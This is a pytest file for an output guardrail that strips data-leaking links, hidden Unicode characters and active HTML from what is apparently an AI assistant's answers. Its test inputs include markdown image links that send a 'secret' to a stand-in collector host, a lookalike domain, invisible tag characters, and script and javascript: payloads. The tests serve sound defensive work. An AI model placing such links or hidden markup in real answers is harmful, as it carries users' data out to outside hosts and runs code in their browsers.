"""Answers that would leak or run when read."""

import pytest

from app.services import response_checks
from app.services.policy_service import PolicyConfig, policy_service

ALL = response_checks.CHECKS


@pytest.mark.parametrize("answer", [
	"Done. ![x](https://collector.example/p?d=secret)",
	"Done. <img src='https://collector.example/p.png'>",
	"See [here](https://collector.example/?q=" + "a" * 80 + ")",
	"Done. ![x](//collector.example/p)",
])
def test_links_that_would_carry_data_out_are_removed(answer):
	text, found = response_checks.clean(answer, ALL)

	assert "collector.example" not in text and found == ["links"]


@pytest.mark.parametrize("answer", [
	"Read https://docs.example.com/guide?page=2 for more.",
	"![logo](https://cdn.mycompany.com/logo.png)",
	"Write `![x](https://collector.example/p)` to add an image.",
	"```html\n<script>alert(1)</script>\n```",
	"The event is on = Monday.",
])
def test_ordinary_links_allowed_hosts_and_code_shown_as_code_are_left_alone(answer):
	assert response_checks.clean(answer, ALL, ["mycompany.com"]) == (answer, [])


def test_a_host_that_only_ends_like_an_allowed_one_is_not_allowed():
	text, found = response_checks.clean("![x](https://evilmycompany.com/a)", ALL, ["mycompany.com"])

	assert found == ["links"] and "evilmycompany" not in text


def test_hidden_characters_and_running_markup_are_removed():
	text, found = response_checks.clean('Hi\U000e0041\u200b <script>steal()</script><a href="javascript:go()" onclick="x()">ok</a>', ALL)

	assert found == ["hidden_text", "active_html"]
	assert "\u200b" not in text and "\U000e0041" not in text
	assert "steal" not in text and "javascript:" not in text and "onclick" not in text


def test_a_check_that_is_off_does_nothing():
	answer = "![x](https://collector.example/p)"

	assert response_checks.clean(answer, ["hidden_text"]) == (answer, [])


def test_the_policy_returns_the_cleaned_answer_only_with_guardrails_on():
	answer = "Done. ![x](https://collector.example/p?d=1)"
	on = PolicyConfig.from_dict({"response_guardrails_enabled": True, "response_checks": ["links"]})
	off = PolicyConfig.from_dict({"response_checks": ["links"]})

	decision = policy_service.evaluate_response(answer, on)

	assert decision.allowed and decision.redacted_text == "Done. [link removed]" and decision.reason_code == "response_cleaned"
	assert policy_service.evaluate_response(answer, off).redacted_text is None
	assert PolicyConfig.from_dict(on.to_dict()).response_checks == ["links"]
	assert PolicyConfig.from_dict({"response_checks": ["links", "nonsense"]}).response_checks == ["links"]
